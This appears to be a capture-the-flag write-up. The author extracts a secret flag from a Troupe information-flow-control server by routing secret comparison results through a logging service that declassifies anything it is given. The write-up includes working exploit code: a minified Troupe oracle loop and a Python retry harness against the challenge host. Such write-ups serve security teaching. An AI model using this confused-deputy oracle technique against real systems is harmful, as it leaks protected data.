---
title: "An old soviet terminal — Misc"
date: "2026-05-30"
---

# An old soviet terminal · misc · 744 pts

**Flag:** `grey{Th3_w4l1S_h4v3_E4r5}`

## Challenge

> Our analysts discovered a forgotten server still operational on an obscure subnet —
> an old decommissioned Soviet-era intelligence network that never got shut down.
> It runs an archaic scripting environment with a "compartmentalization protocol"
> that restricts information flow. Somewhere in its memory there's a TOPSECRET
> transmission. The server isn't very reliable, but extract it.
>
> Hint: `send([serviceName], [data])` e.g. `send(analysisService, ("analyze", self()));`

Connection: `nc challs.nusgreyhats.org 36167`
Handout: `receiver.trp` (server), `terminal.trp` (our skeleton).

**Author: k-hian · 0 solves at time of solve.**

---

## Background: Troupe and Information-Flow Control

**Troupe** is an experimental security-typed actor language by Aslan Askarov
(github.com/TroupeLang/Troupe). It enforces *information-flow control* (IFC)
at the language level: every value carries a *confidentiality label*, and the
runtime prevents a high-security value from influencing a publicly-observable
channel. The source extension is `.trp`.

### Key IFC concepts

**Labels and lattice.** Labels form a lattice. In this challenge the two poles
are `{}` (public / BOT) and TOPSECRET (TOP). The `flowsTo(A, B)` predicate is
true when label A is at most as secret as B. A secret value therefore cannot
*flow to* a public output without an explicit declassify step.

**Blocking level (bl).** Each running process carries a monotonically-rising
*blocking level* `bl`. Every time a process branches on a value whose label is
L, `bl` rises to `lub(bl, L)` — the "taint of the branch path". `bl` can only
go up, never down.

**`declassify`'s two-gate check.** The call
`declassify(content, authority, target_label)` must pass TWO guards:

1. **Block-check:** `flowsTo(bl, target_label)` — the process's current blocking
   level must not exceed the desired output level. If the process has already
   branched on a secret, `bl` is already secret, and this check fails even
   if the node has authority.
2. **Confidentiality check:** `flowsTo(data_label, lub(authority, target_label))`
   — the node's authority must be powerful enough to endorse stripping the
   label off the content.

Both must hold. The order matters: branch on secret first -> block-check fails
even with full authority.

**`receive` and the "presence vs payload" distinction.** When a process calls
`receive`, the Troupe runtime raises `bl` only to the message's *presence*
level (the sender's `bl` at send time), **not** to the data label of the
message payload. The payload value sits in a local variable at whatever label
the sender tagged it; the receiver's `bl` does not rise to that data label
automatically. The receiving process can therefore hold a TOPSECRET-labelled
value in a variable while keeping `bl = BOT` — *so long as it never branches
on that value*. The moment you write `if s then ... else ...` on the secret
boolean, `bl` jumps to TOPSECRET.

This distinction — presence vs payload — is the crux of the whole challenge.

---

## Recon

### Handout files

`receiver.trp` is the server program. Reading it top to bottom:

1. A `transmission` (the flag) is received from outside with TOPSECRET
   clearance, then captured in two service closures.
2. **`logService`** handles `("log", sender, content)` by calling
   `declassify(content, authority, `{}`)` and sending `("logged", result)`
   back to the sender. It is a universal declassifier: it will strip any label
   from *whatever the caller supplies*, using the node's full authority.
3. **`analysisService`** handles two messages:
   - `("analyze", sender)` -> leaks `declassify_with_block(stringLength(transmission), ...)` — a public length.
   - `("compare", sender, idx, ch)` -> computes `(charAt transmission idx) = ch`
     and sends `("comparison", result)` back. The boolean result carries the
     TOPSECRET label because it was derived from the secret string.
4. **`reader`** receives `(tid, f)` pairs and runs `f()`, returning the result
   to `tid`. This is the hook that executes our submitted retriever.
5. `exitAfterTimeout authority 2500 0 ""` — the receiver process kills itself
   after 2500 ms and respawns, creating the timing instability.

`terminal.trp` is our skeleton. It does the `whereis`/`start` handshake to
obtain `logService` and `analysisService`, then sends our `retriever` closure
to the reader and prints `"Message: " ^ <return value>`.

### Live menu discovery

Connecting via `nc challs.nusgreyhats.org 36167` revealed a **themed REPL**,
not a raw code-paste interface:

```
GREY BLOC INTELLIGENCE NETWORK — TERMINAL 7B
[1] Archive
[2] Censorship Desk
[3] Index Clerk
[4] Transmission
[5] Maintenance Log
[6] Self-Destruct
[7] Exit
>>
```

**Option [3] Index Clerk** leaked metadata for free, without needing any code
submission: length = 25, format = `grey{...}`, label = TOP SECRET. That
narrowed the problem to 19 unknown inner characters.

**Option [4] Transmission** is the code-submission entry point. After typing
`4`, the server prompts for program text terminated by a line containing only
`EOF`. The submitted text replaces `<<CODE>>` in `terminal.trp`. The return
value of `retriever()` is displayed as `Message: <value>`. `printString` is
blocked ("Not sufficient authority in getStdout") — the only output channel is
the return value itself, which must be a PUBLIC string.

**Size limit:** submissions exceeding 600 bytes are rejected with
`[SYSTEM] Program exceeds maximum allocation`. This forced aggressive
minification.

---

## Vulnerability: the confused-deputy declassifier

The attack has two ingredients working together.

### Ingredient 1: receive does not taint bl

After calling `send(analysisService, ("compare", self(), idx, ch))` and
receiving the reply with `receive [ hn ("comparison", r) => r ]`, the
variable `r` holds a TOPSECRET-labelled boolean. But the receiver's `bl`
is still BOT — the runtime raised it only to the *presence* label of the
message (the sender's bl at send time, which is BOT), not to the payload's
data label.

This means we can hold the secret result in a variable. We just cannot branch
on it — if we write `if r then ... else ...`, `bl` immediately rises to
TOPSECRET, and any subsequent declassify-to-`{}` will fail the block-check.

### Ingredient 2: logService as confused deputy

`logService` never branches on its `content` argument. It just passes it
straight to `declassify(content, authority, `{}`)` and returns. Because
`logService`'s own `bl` stays at BOT throughout, the block-check
`flowsTo(BOT, {})` is trivially satisfied. The confidentiality check is also
satisfied because the node's authority covers TOPSECRET. So `logService` will
happily declassify any TOPSECRET value we hand it.

The "confused deputy" name applies because `logService` was presumably intended
only for logging public strings. It has no type check on `content`, so an
attacker can supply the TOPSECRET comparison boolean and get it back as a
public value.

### The attack chain

For each flag position `i`, linear-search a charset:

```
1. send(analysisService, ("compare", self(), i, candidate_char))
         -> TOPSECRET boolean `s` arrives; bl stays BOT
2. send(logService, ("log", self(), s))
         -> logService: declassify(s, authority, {}) with bl=BOT
         -> public boolean `p` returned as ("logged", p)
3. receive the public p; bl is still BOT
4. if p then return candidate_char   (* safe: branching on PUBLIC value *)
```

Step 4 branches on `p`, which is now a PUBLIC boolean, so `bl` does not rise.
The TOPSECRET information has been exfiltrated through logService.

### Why the naive approach fails

The negative test `tests/rt/neg/ifc/declassify_with_block01.trp` in the Troupe
repo proves the inverse: if you branch on the TOPSECRET boolean *before*
declassifying it, `bl` rises to TOPSECRET. A subsequent
`declassify(..., authority, {})` then fails the block-check
(`flowsTo(TOPSECRET, {})` is false), throwing a runtime error. The IFC is
correctly enforced — the loophole is entirely in `logService` serving as a
proxy that does the declassify for us while its own `bl` is clean.

---

## Exploitation

### Step 1: the retriever body (code_min.tmpl)

The verbose `code.tmpl` is well over 600 bytes. Minification was required to
fit inside the limit. The minified body strips whitespace, shortens variable
names, and inlines expressions. This is the load-bearing artifact:

```
let val c="__CHARSET__" val n=__CSLEN__
fun f i k=if k<n then let val h=substring(c,k,k+1) val _=send(analysisService,("compare",self(),i,h)) val s=receive[hn("comparison",r)=>r] val _=send(logService,("log",self(),s)) val p=receive[hn("logged",b)=>b] in if p then h else f i(k+1) end else "?"
fun g i=if i<__END__ then (f i 0)^(g(i+1)) else ""
in g __START__ end
```

Template variables `__CHARSET__`, `__CSLEN__`, `__START__`, `__END__` are
substituted by the Python driver before submission. With a 39-character charset
the body is approximately 370 bytes — safely under the limit.

The inner logic of `f i k`:
- `h` = candidate character at position `k` in the charset.
- Send compare request; receive TOPSECRET boolean `s` into local var (bl stays BOT).
- Forward `s` to logService; receive PUBLIC boolean `p` back.
- Branch only on `p` (public): if true, return `h`; else recurse to `k+1`.
- `g` chains positions `START` through `END-1`, concatenating the found chars.

### Step 2: handling the timing window

The receiver calls `exitAfterTimeout authority 2500 0 ""`, so it dies after
2500 ms. Our `terminal.trp` wrapper has its own timeout of 2000 ms. Each
compare+log oracle call is two network round-trips over libp2p. In the worst
case (character at the end of the charset), one flag position requires up to
37 compares + 37 logs = ~74 round-trips, all of which must complete within
the 2.5 s window. Early termination (charset ordered with common chars first)
helps, but many submissions still hit a dead receiver mid-loop and return an
empty teletype or an error.

The strategy was therefore:

- Solve **one flag position per submission** (one call to `g __START__` with
  `__END__ = __START__ + 1`).
- Retry each position with up to 400 connection attempts, catching
  `ConnectionRefusedError`, `ERR_UNSUPPORTED_PROTOCOL`, and
  `[ERROR] Program terminated abnormally`.
- Hardcode the known framing `grey{...}` so positions 0-4 and 24 need no
  queries.

### Step 3: charset ordering and the uppercase re-solve

The first pass used an inner charset ordered by English letter frequency:
`_etaoinshrdlcumwfgypbvkjxqz0123456789`. Positions 5, 13, and 20 returned
`?` (character not found in charset) because the flag contains uppercase T, S,
and E — not in the initial set. A second pass used an expanded 70-character
charset with uppercase letters front-ranked for speed:
`_etaoinshrdlcumwfgypbvkjxqz0123456789TSEABCDFGHIJKLMNOPQRUVWXYZ{}$!@#%`.

The PROGRESS.txt log of the original solve run:

```
[13:39:33] start; flag template = grey{...................}
[13:40:04] pos  6 = 'h' (att 7)   sofar: grey{?h.................}
[13:40:08] pos  7 = '3' (att 0)   sofar: grey{?h3................}
[13:40:14] pos  8 = '_' (att 1)   sofar: grey{?h3_...............}
[13:40:24] pos  9 = 'w' (att 2)   sofar: grey{?h3_w..............}
[13:41:05] pos 13 = '?' (att 7)   sofar: grey{?h3_w4l1?..........}
[13:44:53] pos 22 = 'r' (att 8)   sofar: grey{?h3_w4l1?_h4v3_?4r.}
[13:45:08] pos 23 = '5' (att 3)   sofar: grey{?h3_w4l1?_h4v3_?4r5}
[13:45:08] DONE: grey{?h3_w4l1?_h4v3_?4r5}
```

`att N` = number of failed/timed-out connection attempts before one landed in
an up-window; it is a measure of server flakiness, not of characters tested.

After re-solving the three `?` positions with the expanded charset the complete
flag was confirmed, then independently verified by `verify_run.py` which
re-solved all 25 positions from scratch (including `grey{` and `}`) and
confirmed `MATCH=True` against the candidate.

### Python harness (solve_run.py)

```python
#!/usr/bin/env python3
"""Continuous solver: hardcode grey{...} framing, oracle inner positions 5..23.
One position per submission, infinite retries (server is flaky), log progress."""
import sys, time, os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import solve_menu as M

LEN = 25
INNER_CS = "_etaoinshrdlcumwfgypbvkjxqz0123456789"   # no braces; freq-ordered
PROG = os.path.join(os.path.dirname(os.path.abspath(__file__)), "PROGRESS.txt")

def log(msg):
    line = "[%s] %s" % (time.strftime("%H:%M:%S"), msg)
    print(line, flush=True)
    with open(PROG, "a") as f:
        f.write(line + "\n")

def solve_pos(p, max_attempts=400):
    body = M.build_code(p, p + 1, charset=INNER_CS)
    assert len(body.encode()) <= 600, len(body.encode())
    for att in range(max_attempts):
        try:
            kind, payload, raw = M.submit_body(body, read_result=6.0)
        except Exception as e:
            kind, payload = ("CONN", type(e).__name__)
        if kind == "MSG" and payload and payload != "?":
            return payload, att
        if kind == "MSG" and payload == "?":
            return "?", att   # char not in charset -> expand later
        if att % 15 == 14:
            log("  pos %d still trying (att %d, last=%s)" % (p, att, kind))
        time.sleep(0.3)
    return None, max_attempts

def main():
    flag = list("grey{" + "." * 19 + "}")   # positions 0-4 and 24 known
    log("start; flag template = %s" % "".join(flag))
    for p in range(5, 24):
        ch, att = solve_pos(p)
        if ch is None:
            log("FAILED pos %d after retries" % p); continue
        flag[p] = ch
        log("pos %2d = %r (att %d)   sofar: %s" % (p, ch, att, "".join(flag)))
    log("DONE: %s" % "".join(flag))

if __name__ == "__main__":
    main()
```

The submission protocol (implemented in `solve_menu.py`):

```
connect -> read banner -> send "4\n" + <retriever body> + "\n" + "EOF\n"
        -> read until "TELETYPE OUTPUT" + menu redraws (or timeout)
        -> parse "Message: <result>"
```

---

## Flag & lesson

`grey{Th3_w4l1S_h4v3_E4r5}` — "The walls have ears" in leetspeak.

**Why it worked.** Troupe's IFC correctly prevents branching on a TOPSECRET
value before declassifying it — the block-check on `bl` enforces exactly this.
The vulnerability was `logService`, which calls `declassify(content, authority,
{})` on any content without first branching on it. By routing the TOPSECRET
comparison result through logService, we kept our own `bl` at BOT and let the
deputy do the declassification with its clean blocking-level state. The IFC
machinery worked exactly as designed; the flaw was a service that trusted its
callers not to supply sensitive content. This is the classic confused-deputy
pattern: the deputy has privileges the attacker lacks, and the attacker tricks
the deputy into exercising those privileges on the attacker's behalf.

The reliability fight — a flaky libp2p receiver with a 2.5 s kill timer,
answered by one-position-per-submission plus aggressive retry — was the
engineering layer that turned a correct insight into an accepted flag.
